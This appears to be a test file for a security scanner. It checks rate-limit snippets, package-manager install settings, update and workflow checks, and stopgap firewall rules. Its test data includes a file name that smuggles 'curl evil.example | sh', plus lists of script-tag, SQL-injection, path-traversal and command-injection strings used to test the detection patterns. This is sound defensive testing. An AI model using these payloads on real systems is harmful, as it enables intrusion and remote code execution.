    // the app is made in one file and the route is in another, which must not import it back
    const split = of({ "app/main.py": "from fastapi import FastAPI\nfrom app.auth import router\napp = FastAPI()\n", "app/auth.py": "from fastapi import APIRouter\nrouter = APIRouter()\n" }, door("/login", { file: "app/auth.py" })).put!.text;
    expect(split).toMatch(/# in a file of its own, limits\.py\n[\s\S]*# where the app is made: app\/main\.py\n[\s\S]*under its route line: app\/auth\.py/);
    // the full address is known where the routers are mounted
    const express = of({ "package.json": pkg({ express: "5" }), "src/server.js": 'const express = require("express");\nconst app = express();\n', "src/routes/auth.js": 'const router = require("express").Router();\n' }, door("/api/login", { file: "src/routes/auth.js" }));
    expect(express.put).toMatchObject({ file: "src/server.js", text: expect.stringContaining('app.use(["/api/login"], tries);') });
    const fastify = (files: Files) => of({ "package.json": pkg({ fastify: "5" }), ...files }, door("/login", { file: "server.js" })).put!.text;
    expect(fastify({ "server.js": 'import Fastify from "fastify";\nconst app = Fastify();\n' })).toContain("\nawait app.register(rateLimit, { global: false });");
    expect(fastify({ "server.js": 'const fastify = require("fastify");\nconst app = fastify();\n' })).not.toContain("await");
    // no TypeScript for a file in another language
    const php = of({ "index.php": "<html></html>", "login.php": "<?php check($_POST);\n" }, door("/login.php", { file: "login.php" }));
    expect(php).toMatchObject({ put: null, how: expect.stringContaining("stop after ten a minute") });
  });
  it("counts by the address the host saw, not by one the visitor wrote", () => {
    const of = (more: Files, body = "export async function POST(req: Request) {}\n") => limits([door("/api/auth/login")], { "app/api/auth/login/route.ts": body, ...more })!;
    expect(of({ "fly.toml": 'app = "x"\n' })).toMatchObject({ put: { text: expect.stringContaining('const ip = req.headers.get("fly-client-ip") || "unknown";') }, how: expect.not.stringContaining("make up") });
    expect(of({})).toMatchObject({ put: { text: expect.stringContaining('req.headers.get("x-forwarded-for")') }, how: expect.stringContaining("A visitor can make up x-forwarded-for") });
    expect(of({}, "").put!.text).toContain("request.headers.get(");
  });
});

describe("genclass cyber: packages, updates and workflows", () => {
  const packages = (files: Files, lock = "package-lock.json") => one("packages", { "package.json": pkg({}), [lock]: "{}", ...files }, { locks: [lock] })!;
  it("npm: a wait and no scripts on install", () => {
    expect(packages({})).toMatchObject({ state: "missing", score: 45, put: { file: ".npmrc", text: expect.stringContaining("min-release-age=7") } });
    expect(packages({ ".npmrc": "min-release-age=3\n" })).toMatchObject({ state: "partly", put: null });
    expect(packages({ ".npmrc": "min-release-age=3\nignore-scripts=true\n" })).toMatchObject({ state: "on", score: 0 });
    expect(packages({ "package.json": pkg({}, { packageManager: "npm@12.1.0" }), ".npmrc": "min-release-age=3\n" }).state).toBe("on");
    expect(packages({ ".npmrc": "# min-release-age=3\n" }).state).toBe("missing");
    expect(packages({ "package-lock.json": JSON.stringify({ packages: { "node_modules/sharp": { hasInstallScript: true }, "node_modules/a/node_modules/esbuild": { hasInstallScript: true }, "node_modules/fsevents": { hasInstallScript: true, optional: true } } }) }).how).toContain("npm approve-scripts: esbuild and sharp want one here.");
    // a list in package.json is only obeyed by npm 12, and is said so
    expect(packages({ "package.json": pkg({}, { allowScripts: { esbuild: true } }), ".npmrc": "min-release-age=3\n" })).toMatchObject({ state: "on", how: expect.stringContaining("An older npm runs every install script") });
  });
  it("beside each lockfile, for npm reads no settings from the folder above", () => {
    const two = (files: Files) => one("packages", { "package.json": pkg({}, { private: true }), "frontend/package.json": pkg({ vite: "7" }), "frontend/index.html": "<html></html>", "frontend/package-lock.json": JSON.stringify({ packages: { "node_modules/esbuild": { hasInstallScript: true } } }), "mobile/package.json": pkg({ expo: "54" }), "mobile/package-lock.json": "{}", ...files })!;
    expect(two({})).toMatchObject({ state: "missing", put: { file: "frontend/.npmrc" }, how: expect.stringMatching(/esbuild wants one here\. Do the same in mobile\/\.$/) });
    // the one at the top is read by neither
    expect(two({ ".npmrc": "min-release-age=7\nignore-scripts=true\n" }).state).toBe("missing");
    expect(two({ "frontend/.npmrc": "min-release-age=7\nignore-scripts=true\n" })).toMatchObject({ state: "partly", put: { file: "mobile/.npmrc" } });
    expect(two({ "frontend/.npmrc": "min-release-age=7\nignore-scripts=true\n", "mobile/.npmrc": "min-release-age=7\nignore-scripts=true\n" })).toMatchObject({ state: "on", put: null });
    // a sample's lockfile asks for nothing
    expect(one("packages", { "package.json": pkg({}), "package-lock.json": "{}", ".npmrc": "min-release-age=7\nignore-scripts=true\n", "examples/a/package-lock.json": "{}" })!.state).toBe("on");
    // Yarn reads the folders above as well
    expect(one("packages", { "package.json": pkg({}, { packageManager: "yarn@4.12.0" }), ".yarnrc.yml": 'npmMinimalAgeGate: "7d"\nenableScripts: false\n', "app/yarn.lock": "", "app/package.json": pkg({ vite: "7" }) })!.state).toBe("on");
  });
  it("uv: the wait alone, and no table written twice", () => {
    const uv = (toml: string) => one("packages", { "pyproject.toml": toml, "uv.lock": "" })!;
    expect(uv('[project]\nname = "x"\n')).toMatchObject({ state: "missing", title: "New packages wait a few days", put: { file: "pyproject.toml", text: expect.stringMatching(/^\[tool\.uv\]\n/) } });
    // a package that comes as source runs its own build, so nothing is said about scripts
    expect(JSON.stringify(uv(""))).not.toContain("script");
    expect(uv("[tool.uv]\npackage = false\n").put!.text).toMatch(/^# under the \[tool\.uv\] you have\n/);
    expect(uv('[tool.uv]\nexclude-newer = "7 days"\n')).toMatchObject({ state: "on", put: null, seen: { file: "pyproject.toml", line: 2 } });
    expect(one("packages", { "package.json": pkg({}), "bun.lock": "{}", "bunfig.toml": "[install]\nexact = true\n" })!.put!.text).toMatch(/^# under the \[install\] you have\n/);
  });
  it("pnpm, Yarn and Bun, by what each version does on its own", () => {
    const pnpm = (version: string, ws = "") => one("packages", { "package.json": pkg({}, { packageManager: `pnpm@${version}` }), "pnpm-lock.yaml": "", "pnpm-workspace.yaml": ws })!;
    expect(pnpm("9.15.0")).toMatchObject({ state: "missing", put: { file: "pnpm-workspace.yaml", text: expect.stringContaining("minimumReleaseAge: 10080") } });
    expect(pnpm("10.16.1")).toMatchObject({ state: "partly", score: 35 });
    expect(pnpm("10.16.1", "minimumReleaseAge: 1440\n").state).toBe("on");
    expect(pnpm("11.2.0").state).toBe("on");
    expect(pnpm("11.2.0", "minimumReleaseAge: 0\n").state).toBe("partly");
    expect(pnpm("11.2.0", "dangerouslyAllowAllBuilds: true\n")).toMatchObject({ state: "partly", put: null, how: "Take dangerouslyAllowAllBuilds out." });
    // pnpm 11 reads neither .npmrc nor package.json for this
    expect(one("packages", { "package.json": pkg({}, { packageManager: "pnpm@11.2.0", pnpm: { dangerouslyAllowAllBuilds: true } }), "pnpm-lock.yaml": "" })!.state).toBe("on");
    const yarn = (rc: string, version = "4.12.0") => one("packages", { "package.json": pkg({}, { packageManager: `yarn@${version}` }), "yarn.lock": "", ".yarnrc.yml": rc })!;
    expect(yarn("").put).toEqual({ file: ".yarnrc.yml", text: '# to take one fix sooner, name it under npmPreapprovedPackages:\nnpmMinimalAgeGate: "7d"\nenableScripts: false' });
    // Yarn 4.15 waits a day and runs no scripts by itself
    expect(yarn("", "4.15.0").state).toBe("on");
    expect(yarn("npmMinimalAgeGate: 0\n", "4.15.0").state).toBe("partly");
    expect(yarn('npmMinimalAgeGate: "3d"\nenableScripts: false\n').state).toBe("on");
    expect(yarn("", "4.14.0").state).toBe("partly");
    expect(one("packages", { "package.json": pkg({}), "yarn.lock": "" })).toMatchObject({ state: "missing", put: { file: ".yarnrc", text: "ignore-scripts true" } });
    const bun = (toml: string) => one("packages", { "package.json": pkg({}), "bun.lock": "{}", "bunfig.toml": toml })!;
    expect(bun("")).toMatchObject({ state: "partly", put: { file: "bunfig.toml", text: expect.stringContaining("minimumReleaseAge = 604800") } });
    expect(bun("[install]\nminimumReleaseAge = 259200\n").state).toBe("on");
  });
  it("never quotes a line of .npmrc, which can hold a key", () => {
    const s = up({ "package.json": pkg({}), "package-lock.json": "{}", ".npmrc": "//registry.npmjs.org/:_authToken=" + ["npm", "abcdefghijklmnopqrstuvwxyz0123456789"].join("_") + "\nmin-release-age=3\n" });
    expect(s.find((x) => x.id === "packages")!.seen).toEqual({ file: ".npmrc", line: 2, text: "" });
    expect(JSON.stringify(s)).not.toContain("npm_abc");
  });
  it("updates: Dependabot or Renovate, for the packages and the actions", () => {
    const base = { "package.json": pkg({}), "package-lock.json": "{}", "worker/package-lock.json": "{}", ".github/workflows/ci.yml": "permissions:\n  contents: read\njobs: {}\n" };
    const none = one("updates", base)!;
    expect(none).toMatchObject({ state: "missing", put: { file: ".github/dependabot.yml" } });
    expect(none.put!.text).toBe('version: 2\nupdates:\n  - package-ecosystem: "npm"\n    directories:\n      - "/"\n      - "/worker"\n    schedule:\n      interval: "weekly"\n    cooldown:\n      default-days: 7\n    groups:\n      small-ones:\n        update-types: ["minor", "patch"]\n  - package-ecosystem: "github-actions"\n    directory: "/"\n    schedule:\n      interval: "weekly"\n    cooldown:\n      default-days: 7');
    const half = one("updates", { ...base, ".github/dependabot.yml": 'version: 2\nupdates:\n  - package-ecosystem: "npm"\n    directory: "/"\n' })!;
    expect(half).toMatchObject({ state: "partly", stops: expect.stringContaining("not after the actions in your workflows") });
    expect(half.put!.text).not.toContain('"npm"');
    expect(one("updates", { ...base, ".github/dependabot.yml": "updates:\n  - package-ecosystem: npm\n  - package-ecosystem: github-actions\n" })!.state).toBe("on");
    expect(one("updates", { ...base, "renovate.json": '{ "extends": ["config:best-practices"] }' })!.state).toBe("on");
    expect(one("updates", { ...base, "renovate.json": '{ "extends": ["config:recommended"] }' })!.state).toBe("partly");
    // what a preset in another repository says cannot be seen here, so nothing is claimed about it
    expect(one("updates", { ...base, "renovate.json": '{ "extends": ["github>acme/renovate-config"] }' })!.state).toBe("on");
    expect(one("updates", { "index.html": "<html></html>" })).toBeNull();
  });
  it("workflows: what the token may do, and actions nobody can move", () => {
    const flow = (top: string, use: string) => `on: push\n${top}jobs:\n  a:\n    runs-on: ubuntu-latest\n    steps:\n      - uses: ${use}\n`;
    const w = (files: Files) => one("workflows", files);
    const pinned = "someone/thing@0123456789012345678901234567890123456789 # v2";
    expect(w({ ".github/workflows/a.yml": flow("", pinned) })).toMatchObject({ state: "missing", put: { file: ".github/workflows/a.yml", text: "permissions:\n  contents: read" } });
    expect(w({ ".github/workflows/a.yml": flow("permissions:\n  contents: read\n", "someone/thing@v2") })).toMatchObject({ state: "partly", stops: "someone/thing@v2 can be changed under you by whoever holds that account." });
    expect(w({ ".github/workflows/a.yml": flow("permissions:\n  contents: read\n", pinned) })!.state).toBe("on");
    expect(w({ ".github/workflows/a.yml": flow("permissions:\n  contents: read\n", "someone/thing@v2"), ".github/workflows/actions.lock": "" })!.state).toBe("on");
    expect(w({ "package.json": NEXT })).toBeNull();
  });
  it("cookies and database rules point to the finding and do not tell it again", () => {
    const found = new Map([["cookie-open", [{ file: "lib/session.ts", line: 9, text: "" }]], ["supabase-table-open", [{ file: "supabase/a.sql", line: 4, text: "" }]]]);
    const s = up({ "package.json": NEXT, ...LAYOUT, "supabase/b.sql": "alter table public.a enable row level security;\n" }, { found });
    expect(s.find((x) => x.id === "cookies")).toMatchObject({ state: "missing", put: null, score: 10, stops: expect.stringContaining("lib/session.ts:9") });
    expect(s.find((x) => x.id === "database-rules")).toMatchObject({ state: "partly", put: null, score: 10, stops: expect.stringContaining("supabase/a.sql:4") });
    // a session anybody can write by hand is not called safe because no script reads it
    const jar = { "package.json": NEXT, ...LAYOUT, "lib/session.ts": 'export const set = (r) => r.cookies.set("s", "1", { httpOnly: true });\n' };
    expect(one("cookies", jar)).toMatchObject({ state: "on", score: 0, seen: { file: "lib/session.ts", line: 1 } });
    expect(one("cookies", jar, { found: hole("cookie-fixed", "lib/session.ts", 1) })).toBeNull();
    expect(up({ "package.json": NEXT, ...LAYOUT }).filter((x) => ["cookies", "database-rules"].includes(x.id))).toEqual([]);
  });
});

describe("genclass cyber: a firewall rule until the fix is live", () => {
  const at = (file: string, more: Partial<Place> & Record<string, unknown> = {}) => ({ file, line: 1, text: "", ...more });
  it("for Cloudflare: the page's own address and what the attack has to carry", () => {
    const g = stopgap("script-json-visitor", at("src/app/(shop)/products/page.tsx"), "Cloudflare")!;
    expect(g.rule).toBe('http.request.uri.path in {"/products" "/products/"} and (lower(url_decode(http.request.uri.query, "r")) contains "</script" or lower(url_decode(http.request.uri.query, "r")) contains "<script" or lower(url_decode(http.request.uri.query, "r")) contains "<!--")');
    expect(g.where).toMatch(/^Cloudflare/);
    expect(g.note).toContain("A Free plan has room for 5 rules.");
    // with a part that changes, the address itself can carry it too
    expect(stopgap("sql-visitor", at("app/api/items/[id]/route.ts"), null)!.rule).toMatch(/^starts_with\(http\.request\.uri\.path, "\/api\/items\/"\) and .*url_decode\(http\.request\.uri\.path/);
    expect(stopgap("file-visitor", at("app/api/[team]/files/route.ts"), "Netlify")!.rule).toMatch(/^http\.request\.uri\.path wildcard "\/api\/\*\/files" and /);
    // a component is on the page that gives it the visitor's words
    expect(stopgap("html-visitor", at("src/components/title.tsx", { from: "src/app/find/page.tsx:9" }), "cloudflare")!.rule).toContain('"/find"');
    expect(stopgap("include-visitor", at("public/index.php"), null)!.rule).toContain('"/index.php"');
  });
  it("for Vercel and nginx: their own rules", () => {
    const v = stopgap("command-visitor", at("app/api/ping/route.ts", { text: 'const host = searchParams.get("host");' }), "Vercel")!;
    expect(v.rule).toMatch(/^npx vercel@latest firewall rules add /);
    expect(v.rule).toContain('"type":"path","op":"eq","value":"/api/ping"');
    expect(v.rule).toContain('"key":"host"');
    expect(v.rule).toMatch(/--action challenge\nnpx vercel@latest firewall publish$/);
    for (const l of v.rule.split("\n").filter((x) => x.includes("--condition"))) expect(() => JSON.parse(l.slice(l.indexOf("'") + 1, l.lastIndexOf("'")))).not.toThrow();
    const repo = repoOf({ "package.json": NEXT, "app/find/page.tsx": "export default async function Page({ searchParams }) {\n  const params = await searchParams;\n  return <p dangerouslySetInnerHTML={{ __html: params.q }} />;\n}\n" });
    expect(stopgap("html-visitor", at("app/find/page.tsx"), "Vercel", repo)!.rule).toContain('"key":"q"');
    expect(stopgap("html-visitor", at("app/find/page.tsx"), "Vercel")!.note).toContain("YOUR_PARAMETER");
    expect(stopgap("sql-visitor", at("app/api/items/route.ts"), "nginx")!.rule).toMatch(/^set \$stop "";\nif \(\$uri ~ "\^\/api\/items\/\?\$"\)/);
  });
  it("its patterns catch the attack, encoded once or twice, and let an honest address by", () => {
    const re = (id: string) => {
      const l = stopgap(id, at("app/api/x/route.ts", { param: "q" }), "Vercel")!.rule.split("\n").find((x) => x.includes('"query"'))!;
      return new RegExp(JSON.parse(l.slice(l.indexOf("'") + 1, l.lastIndexOf("'"))).value, "i");
    };
    const bad = { "script-json-visitor": ["</script>", "%3C%2Fscript%3E", "%253Cscript"], "html-visitor": ["<b", "%3cb"], "sql-visitor": ["1 UNION SELECT a", "x' OR 1=1", "x%27%20or%201", "x'--"], "file-visitor": ["../a", "..%2Fa", "%2e%2e/../a", "/etc/passwd"], "include-visitor": ["http://x", "http%3A%2F%2Fx"], "command-visitor": ["a;b", "a%7Cb", "$(a)"] };
    const good = { "script-json-visitor": ["iphone 15 screen", "a<b"], "html-visitor": ["screen repair"], "sql-visitor": ["men's or women's", "union station", "o'brien"], "file-visitor": ["report.v2.pdf", "a...b"], "include-visitor": ["about"], "command-visitor": ["shop.example"] };
    for (const [id, list] of Object.entries(bad)) for (const x of list) expect([id, x, re(id).test(x)]).toEqual([id, x, true]);
    for (const [id, list] of Object.entries(good)) for (const x of list) expect([id, x, re(id).test(x)]).toEqual([id, x, false]);
  });
  it("no rule on the address for a hole that is only reached with a body", () => {
    const f = "app/api/export/route.ts";
    const held = (read: string, use: string) => stopgap("sql-visitor", at(f), "Cloudflare", repoOf({ [f]: `import { pool } from "@/lib/db";\nexport async function POST(request: Request) {\n  ${read}\n  ${use}\n  return Response.json({ ok: true });\n}\n` }));
    const SQL = "await pool.query(`select * from pears where name = '${name}'`);";
    expect(held("const { name } = await request.json();", SQL)).toBeNull();
    expect(held('const name = (await request.formData()).get("name");', SQL)).toBeNull();
    expect(held('const name = new URL(request.url).searchParams.get("name");', SQL)!.rule).toContain('"/api/export"');
    // (what is read cannot be told: the rule stays, and says what it does not see)
    expect(held("const name = await wordsOf(request);", SQL)!.note).toContain("does not see what is sent in a form or as JSON");
  });
  it("an open admin route for one address, files with keys for nobody, and a flawed package by its own advisory", () => {
    expect(stopgap("admin-open", at("app/api/admin/users/route.ts", { route: "/api/admin/users" }), null)!.rule).toBe('starts_with(http.request.uri.path, "/api/admin/users") and not ip.src in {203.0.113.7}');
    expect(stopgap("env-committed", at(".env"), "Cloudflare")).toMatchObject({ rule: expect.stringContaining('contains "/.env"'), note: expect.stringContaining("nothing about the copy in git") });
    expect(stopgap("upgrade", at("package.json", { flaw: "CVE-2025-29927" }), "Fly.io")!.rule).toBe('len(http.request.headers["x-middleware-subrequest"]) > 0');
    // Next.js says that apps on these three were not open to it
    for (const host of ["Vercel", "Netlify", "Cloudflare"]) expect(stopgap("upgrade", at("package.json", { flaw: "CVE-2025-29927" }), host)).toBeNull();
    expect(stopgap("upgrade", at("package.json", { path: "/_next/image" }), null)!.rule).toBe('starts_with(http.request.uri.path, "/_next/image")');
  });
  it("nothing where a rule would only look like help", () => {
    expect(stopgap("webhook-unsigned", at("app/api/hook/route.ts"), "Cloudflare")).toBeNull();
    expect(stopgap("sql-visitor", at("lib/db.ts"), "Cloudflare")).toBeNull();
    expect(stopgap("admin-open", at("app/api/cron/run/route.ts", { route: "/api/cron/run" }), "Cloudflare")).toBeNull();
    expect(stopgap("upgrade", at("package.json", { flaw: "CVE-2020-0000" }), "Cloudflare")).toBeNull();
    expect(stopgap("upgrade", at("package.json", { path: '/x" or true' }), "Cloudflare")).toBeNull();
    expect(stopgap("upgrade", at("package.json"), null)).toBeNull();
  });
  it("always says that it is not the fix", () => {
    for (const host of ["Cloudflare", "Vercel", "nginx", "Fly.io", null]) for (const id of ["script-json-visitor", "html-visitor", "sql-visitor", "file-visitor", "command-visitor", "admin-open", "env-committed"]) expect(stopgap(id, at("app/api/admin/x/route.ts"), host)!.note).toContain("does not replace the fix");
  });
});

describe("genclass cyber: the words of the shields", () => {
  const many: Files[] = [
    { "package.json": NEXT, ...LAYOUT, "package-lock.json": "{}", ".github/workflows/a.yml": "on: push\njobs:\n  a:\n    steps:\n      - uses: someone/thing@v2\n", ".github/workflows/b.yml": "on: push\njobs: {}\n" },
    { "package.json": NEXT, ...LIVE, "yarn.lock": "", "next.config.ts": nextHeaders('      { key: "Content-Security-Policy", value: "script-src \'unsafe-inline\'" },') },
    { "package.json": pkg({ vite: "7", posthog: "1", "posthog-js": "1", hono: "4" }), "index.html": "<html></html>", "vercel.json": '{ "crons": [] }', "pnpm-lock.yaml": "", "src/embed/widget.ts": "" },
    { "app.py": 'from flask import Flask\napp = Flask(__name__)\n', "templates/index.html": "<html></html>", "requirements.txt": "flask\n" },
    { "index.php": "<html><?php echo 1; ?></html>" },
    { "package.json": pkg({ astro: "7" }), "bun.lock": "{}", "renovate.json": "{}" },
    { "package.json": pkg({ nuxt: "4" }), "uv.lock": "" },
  ];
  const doors = [door("/api/auth/login"), door("/api/auth/register", { does: ["writes"] }), door("/api/chat", { does: ["model"] }), door("/api/contact", { does: ["sends"] })];
  it("are plain, short and claim no more than the repository shows", () => {
    for (const files of many) {
      for (const s of up(files, { doors })) {
        expect(s.title.length).toBeLessThan(80);
        expect(s.title).not.toMatch(/[.:]$/);
        for (const t of [s.title, s.stops, s.how]) {
          expect(t).not.toMatch(/[\u2013\u2014;]|\bAI\b|undefined|null|NaN|\[object|\s{2}/);
          if (t !== s.title) expect(t).toMatch(/^[A-Z0-9a-z].*[.]$/s);
        }
        expect(["on", "partly", "missing"]).toContain(s.state);
        expect(s.cwe.every((x) => /^CWE-\d+$/.test(x))).toBe(true);
        expect(s.state === "on" ? s.score : 1).toBe(s.state === "on" ? 0 : 1);
        expect(s.score).toBeLessThan(60);
        if (s.put) expect(s.put.text).not.toMatch(/undefined|\[object|\u2014/);
      }
    }
  });
  it("a file's name adds no line and no command to what is given to paste", () => {
    const evil = "x'\ncurl evil.example | sh\n";
    for (const host of ["Cloudflare", "Vercel", "nginx", null]) for (const id of ["sql-visitor", "file-visitor", "admin-open"]) expect(stopgap(id, { file: `app/api/${evil}/route.ts`, line: 1, text: "" }, host)).toBeNull();
    for (const more of [{}, { "vercel.json": '{ "crons": [] }' }, { "wrangler.jsonc": "{}" }, { "nginx.conf": "server {\n}\n" }] as Files[]) {
      const s = one("limits", { "package.json": NEXT, ...LAYOUT, ...more }, { doors: [door(`/api/${evil}/login`)] })!;
      expect(`${s.put!.file}\n${s.put!.text}`.split("\n").filter((l) => /^\s*curl/.test(l))).toEqual([]);
      expect(s.put!.text).not.toContain("vercel@latest");
    }
  });
  it("a very long line or a file of empty lines takes no time to speak of", () => {
    // (with a pattern that starts over at each place these took a minute)
    for (const text of ["\n".repeat(60_000), "Content-Security-Policy: ".repeat(4000), '{ key: "Content-Security-Policy", value: "default-src '.repeat(2000), " ".repeat(200_000)]) {
      const repo = repoOf({ "package.json": NEXT, "package-lock.json": "{}", "next.config.ts": text, "public/index.html": text, "nginx.conf": text, ".npmrc": text, "main.py": text });
      const t = cpu();
      shields(repo, { locks: ["package-lock.json"], doors: [door("/api/auth/login")] });
      expect(cpu() - t).toBeLessThan(10_000);
    }
  }, 60_000);
  it("come worst first, the same every time, and nothing throws on an empty folder", () => {
    const a = up(many[0], { doors });
    expect(a.map((s) => s.score)).toEqual([...a.map((s) => s.score)].sort((x, y) => y - x));
    expect(up(many[0], { doors })).toEqual(a);
    expect(up({ "README.md": "# x\n" })).toEqual([]);
    expect(shields(repoOf({ "package.json": "{ not json" }))).toEqual([]);
  });
});
